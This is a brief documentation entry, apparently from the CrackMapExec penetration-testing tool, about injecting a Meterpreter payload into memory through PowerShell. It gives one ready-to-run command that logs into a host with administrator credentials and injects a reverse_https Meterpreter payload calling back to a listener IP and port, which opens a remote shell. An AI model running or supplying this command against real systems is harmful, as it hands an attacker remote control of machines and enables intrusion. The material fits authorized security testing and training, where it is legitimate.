#Meterpreter Injection
CrackMapExec automates in-memory Meterpreter injection using PowerShell: in the following example we're injecting a Meterpreter ```reverse_https``` payload, using the ```--met-options``` flag we specify the listeners IP and port:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject met_reverse_https --met-options 172.16.112.1 9000
```